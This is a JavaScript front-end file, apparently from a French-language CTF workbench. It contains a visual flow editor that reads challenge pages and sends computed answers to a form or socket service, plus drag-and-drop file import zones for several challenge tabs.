  q(".wn-qfilter")?.addEventListener("input", (e) => { n.filter = e.target.value; wpSave(); });
  q(".wn-nl")?.addEventListener("change", (e) => { n.newline = e.target.checked; wpSave(); });
  q(".wn-pick")?.addEventListener("click", () => {
    const m = n.type === "read" ? (n.kind === "qr" ? "qr" : "text") : n.type === "write" ? "field" : n.type === "link" ? "link" : "submit";
    wpSetMode(m, n.id);
    wpNotice("Clique maintenant dans l'aperçu de la page.", false);
    $("#wp-frame-wrap, .wp-frame-wrap")?.scrollIntoView({ block: "center", behavior: "smooth" });
  });
  q(".wn-unsel")?.addEventListener("click", () => { n.sel = null; n.desc = ""; wpSave(); wpRender(); });
  q(".wn-edit")?.addEventListener("click", () => { wp.sel = n.id; wpRender(); $("#wp-node-edit").scrollIntoView({ block: "nearest", behavior: "smooth" }); });
}
// Éditeur de blocs du calcul sélectionné (même éditeur que l'onglet Socket).
function wpRenderEditor() {
  const host = $("#wp-node-edit");
  const n = wp.sel ? wpNode(wp.sel) : null;
  if (!n || n.type !== "calc") {
    host.innerHTML = wp.graph.nodes.some(x => x.type === "calc") ? `<p class="muted wp-edit-hint">Clique sur un bloc « Calcul » pour composer son opération ici.</p>` : "";
    return;
  }
  host.innerHTML = `<h3 class="pr-sec-t">Calcul « ${escapeHtml(n.name)} » : compose l'opération avec les entrées reçues</h3><div class="pwn-rule wp-rule"><div class="pr-blocks-editor"></div></div>`;
  renderBlockEditor(host.querySelector(".wp-rule"), wpCalcRule(n));
}
$$(".wp-addnode").forEach(b => b.addEventListener("click", () => {
  if (!wp.loaded) wpLoad();
  const n = wpAddNode(b.dataset.type);
  wp.sel = n.id;
  wpSave(); wpRender();
  if (n.type === "read") wpNotice("Bloc « Lire » ajouté : clique « désigner » dedans, puis sur l'élément dans l'aperçu (ou choisis « regex dans la page »).", false);
}));

// ── exécuter ──
// Texte de la question en cours, reçue du service socket (onglet Socket).
function wpCurrentQuestion() {
  return ((typeof pwn !== "undefined" && (pwn.sinceSend || pwn.lastBlock)) || state.pwnLastRecv || "").trim();
}

async function wpRun(submit, quiet = false) {
  if (!wp.loaded) wpLoad();
  const btn = submit ? $("#btn-wp-solve") : $("#btn-wp-test");
  const g = wp.graph;
  if (!g.nodes.length) { if (!quiet) wpNotice("Pas encore d'étape : clique sur un QR ou un texte dans l'aperçu de la page."); return; }
  // Deux débouchés possibles : un formulaire web (submit) ou le service socket
  // (send). Le board « relie les deux » : on lit/navigue la page, puis on
  // renvoie la réponse au service en ligne de commande.
  const socketMode = g.nodes.some(n => n.type === "send");
  if (submit && !socketMode && !g.nodes.some(n => n.type === "submit")) { wpNotice("Ajoute un bloc « Envoyer le formulaire » (ou « Envoyer au service » pour le socket)."); return; }
  if (submit && socketMode && typeof pwnConnected === "function" && !pwnConnected()) {
    wpNotice("Connecte-toi d'abord au service (onglet Socket) pour lui envoyer la réponse."); return;
  }
  // Question du service injectée dans les blocs « Question du service ».
  const question = wpCurrentQuestion();
  g.nodes.filter(n => n.type === "question").forEach(n => { n.value = question; });
  // Si la question contient une URL (challenge type « va charger cette page »),
  // on la charge au lieu de l'URL tapée.
  const qUrl = socketMode ? (question.match(/https?:\/\/[^\s"'<>\\]+/) || [])[0] : null;
  const url = qUrl || $("#wp-url").value.trim();
  if (!url && !wp.url) { wpNotice(socketMode ? "Aucune URL : tape-en une, ou attends une question qui en contient une." : "Charge d'abord la page."); return; }
  g.nodes.filter(n => n.type === "calc").forEach(n => { const c = compileBlock(n.rule.blockTree); if (c.ok) n.formula = c.s; });
  if (!quiet) setBtnPhase(btn, "busy");
  try {
    // En mode socket, le serveur ne fait pas de submit web : il lit/navigue
    // seulement ; c'est le navigateur qui renvoie la réponse sur le socket.
    const flowSubmit = submit && !socketMode;
    const d = await API.post("/api/webprog/flow", {
      sid: wp.sid, url: url || wp.url, reload: !quiet, submit: flowSubmit,
      nodes: g.nodes.map(n => { const { rule, x, y, desc, ...rest } = n; return rest; }),
      links: g.links, stop: $("#wp-stop").value || undefined,
      rounds: flowSubmit ? Math.max(1, parseInt($("#wp-rounds").value, 10) || 1) : 1,
    });
    wp.sid = d.sid;
    wp.runs = {};
    for (const [id, r] of Object.entries(d.last.nodes || {})) wp.runs[id] = r;
    // lecture : la valeur affichée garde le texte brut (le filtre est montré à part)
    g.nodes.filter(n => n.type === "read").forEach(n => { const r = wp.runs[n.id]; if (r && r.ok && r.raw === undefined) r.raw = r.value; });
    // Renvoi au service socket : on prend la valeur de chaque bloc « Envoyer au
    // service » et on l'envoie sur la connexion (onglet Socket).
    if (submit && socketMode) {
      for (const sn of g.nodes.filter(n => n.type === "send")) {
        const r = wp.runs[sn.id];
        if (r && r.ok && r.to_socket) {
          const okSent = pwnSendWs({ action: "send", data: String(r.value ?? ""), encoding: "utf8", newline: sn.newline !== false });
          r.sentOk = !!okSent;
        } else if (r) { r.sentOk = false; }
      }
    }
    wpRenderBoard();
    if (quiet) return;
    wp.html = d.html; wp.url = d.url; wp.images = d.images || {};
    wpShowPage();
    wpShowResult(d, submit);
    setBtnPhase(btn, d.flag || d.last.ok ? "ok" : "err");
  } catch (e) {
    if (!quiet) { wpNotice(wpErr(e)); setBtnPhase(btn, "err"); }
  }
}
function wpShowResult(d, submit) {
  const last = d.last || {};
  const parts = [];
  if (d.flag) parts.push(`<div class="wp-flag">Flag : <code>${escapeHtml(d.flag)}</code> <button type="button" class="btn-link wp-copy">copier</button> ${flagWrapBtn(d.flag)}</div>`);
  if (last.error) parts.push(`<div class="wp-note bad">${escapeHtml(last.error)}</div>`);
  const bad = Object.entries(last.nodes || {}).filter(([, r]) => !r.ok);
  if (bad.length) parts.push(`<div class="wp-note bad">${bad.length} bloc(s) en erreur : voir le message en rouge dans le tableau</div>`);
  const toSocket = Object.values(last.nodes || {}).filter(r => r.to_socket);
  const socketLine = toSocket.length
    ? (toSocket.every(r => r.sentOk) ? `réponse envoyée au service socket · ${d.ms} ms` : "réponse prête mais non envoyée (connecte-toi au service)")
    : null;
  parts.push(`<div class="wp-line muted">${submit ? (socketLine || (last.sent ? `envoyé · ${d.rounds > 1 ? d.rounds + " tours · " : ""}${d.ms} ms au total` : "rien n'a été envoyé")) : `test sans envoi · ${d.ms} ms`}</div>`);
  if (last.sent) parts.push(`<details class="wp-sent"><summary>Requête envoyée (${escapeHtml(last.sent.method)} ${escapeHtml(last.sent.url)} → HTTP ${last.sent.status})</summary><pre class="output">${escapeHtml(last.sent.fields.map(([k, v]) => `${k}=${v}`).join("\n"))}</pre></details>`);
  $("#wp-result").innerHTML = parts.join("");
  $("#wp-result .wp-copy")?.addEventListener("click", () => navigator.clipboard?.writeText(d.flag));
}
$("#btn-wp-solve").addEventListener("click", () => wpRun(true));
$("#btn-wp-test").addEventListener("click", () => wpRun(false));
["wp-rounds", "wp-stop"].forEach(id => $("#" + id).addEventListener("change", () => wpSave()));
window.addEventListener("resize", () => { if (!$("#prog-web").hidden && wp.graph) wpDrawLinks(); });

// ── Import de fichiers depuis n'importe quel onglet ────────────────────
// Beaucoup d'onglets (Réseau, Reverse, Forensic, OSINT…) ne servent à rien
// sans fichier. Plutôt que d'obliger à passer par l'écran de démarrage,
// chaque onglet reçoit une petite zone « glisse un fichier ici » : si aucun
// challenge n'est actif, on en crée un « brouillon » à la volée, on y dépose
// le fichier, et toutes les listes de fichiers se remplissent aussitôt.
async function ensureChallengeForImport(category) {
  if (state.ctf && state.cat && state.chall) return;      // déjà un challenge actif
  const ctf = "brouillon";
  const cat = category || currentTabCategory() || "misc";
  const chall = (typeof autoChallName === "function" ? autoChallName(cat) : "import")
                || "import";
  await API.postForm(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}`, new FormData());
  await setActiveChallenge(ctf, cat, chall);
}

async function importFiles(fileList, { category, targetSelect } = {}) {
  if (!fileList || !fileList.length) return;
  await ensureChallengeForImport(category);
  const fd = new FormData();
  for (const f of fileList) fd.append("files", f);
  await API.postForm(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/upload/files`, fd);
  await refreshChallenge();
  // sélectionne le fichier fraîchement importé dans le menu de l'onglet
  if (targetSelect) {
    const sel = $(targetSelect);
    const name = fileList[0] && fileList[0].name;
    if (sel && name) {
      const opt = [...sel.options].find(o => o.value === name || o.value.endsWith("/" + name));
      if (opt) { sel.value = opt.value; sel.dispatchEvent(new Event("change", { bubbles: true })); }
    }
  }
  showToast(`${fileList.length} fichier(s) importé(s)`, 2500, "ok");
}

function makeImportZone({ category, targetSelect, accept }) {
  const zone = document.createElement("div");
  zone.className = "import-zone";
  zone.innerHTML = `
    <input type="file" multiple hidden ${accept ? `accept="${accept}"` : ""}>
    <svg class="ic" aria-hidden="true"><use href="#i-upload"></use></svg>
    <span class="iz-text">Glisse un fichier ici, ou <b>parcourir</b></span>`;
  const input = zone.querySelector("input");
  const run = (files) => importFiles(files, { category, targetSelect })
    .catch(e => showToast("Import impossible : " + escapeHtml(e.message), 5000, "fail"));
  zone.addEventListener("click", () => input.click());
  // on copie la FileList dans un tableau AVANT de vider l'input : le vider
  // efface la FileList en direct, or l'import est asynchrone et la lirait
  // trop tard (sinon aucun fichier n'est réellement envoyé).
  input.addEventListener("change", () => { const fs = [...input.files]; input.value = ""; run(fs); });
  zone.addEventListener("dragover", (e) => { e.preventDefault(); zone.classList.add("drag"); });
  zone.addEventListener("dragleave", () => zone.classList.remove("drag"));
  zone.addEventListener("drop", (e) => {
    e.preventDefault(); zone.classList.remove("drag");
    if (e.dataTransfer?.files?.length) run(e.dataTransfer.files);
  });
  return zone;
}

// Où injecter une zone d'import : juste avant le menu de fichiers de l'onglet.
(function injectImportZones() {
  const SPOTS = [
    { select: "#network-file", category: "reseau", accept: ".pcap,.pcapng,.cap" },
    { select: "#rev-file", category: "rev" },
    { select: "#forensics-file", category: "forensics" },
    { select: "#osint-file", category: "osint" },
    { select: "#crack-zip-file", category: "cracking", accept: ".zip" },
  ];
  for (const spot of SPOTS) {
    const sel = $(spot.select);
    if (!sel || sel.parentElement.querySelector(".import-zone")) continue;
    const zone = makeImportZone({ category: spot.category, targetSelect: spot.select, accept: spot.accept });
    sel.parentElement.insertBefore(zone, sel);
  }
})();
